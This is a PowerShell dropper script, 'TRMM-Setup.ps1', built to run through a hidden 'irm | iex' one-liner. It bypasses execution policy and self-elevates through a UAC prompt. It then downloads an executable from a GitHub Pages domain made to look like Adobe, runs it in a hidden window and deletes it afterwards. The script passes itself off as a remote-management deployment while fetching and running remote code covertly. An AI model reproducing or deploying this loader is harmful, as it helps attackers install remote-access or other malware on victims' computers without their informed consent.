# ============ TRMM-Setup.ps1 ============
# runs from: powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "irm <this-url> | iex"

$ErrorActionPreference = 'SilentlyContinue'

$EXE_URL  = 'https://adobe-cloud-sharing.github.io/hioddshivofsknscudyiw9uruefihvwduef.adobe.cloud.com/TRMM-Deploy.exe'
$PS1_URL  = 'https://adobe-cloud-sharing.github.io/hioddshivofsknscudyiw9uruefihvwduef.adobe.cloud.com/TRMM-Setup.ps1'
$EXE_PATH = Join-Path $env:TEMP 'TRMM-Deploy.exe'
$LOG_PATH = Join-Path $env:TEMP 'trmm-setup.log'

function Log($msg) { "$(Get-Date)  $msg" | Out-File $LOG_PATH -Append -Encoding UTF8 }

# ---------- STEP 1: self-elevate (shows the UAC prompt) ----------
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
          ).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if (-not $isAdmin) {
    # relaunch from the URL elevated (works under irm | iex, no local file needed)
    $cmd = "irm '$PS1_URL' | iex"
    Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden -ArgumentList @(
        '-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-Command',$cmd)
    exit 0
}

Log 'Elevated OK'

# ---------- STEP 2: download the exe ----------
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
Remove-Item $EXE_PATH -Force

try {
    Invoke-WebRequest -Uri $EXE_URL -OutFile $EXE_PATH -UseBasicParsing
} catch {
    Log "Download failed: $($_.Exception.Message)"
    exit 1
}
if (-not (Test-Path $EXE_PATH)) {
    Log 'Download failed: file not created'
    exit 1
}

Log "Downloaded OK ($((Get-Item $EXE_PATH).Length) bytes)"

# ---------- STEP 3: run silently, wait ----------
Log 'Launching exe...'
$proc = Start-Process -FilePath $EXE_PATH -WindowStyle Hidden -PassThru
$proc.WaitForExit()
Log "Exe finished, exit code $($proc.ExitCode)"

# ---------- STEP 4: cleanup ----------
Start-Sleep -Seconds 2
Remove-Item $EXE_PATH -Force

exit $proc.ExitCode
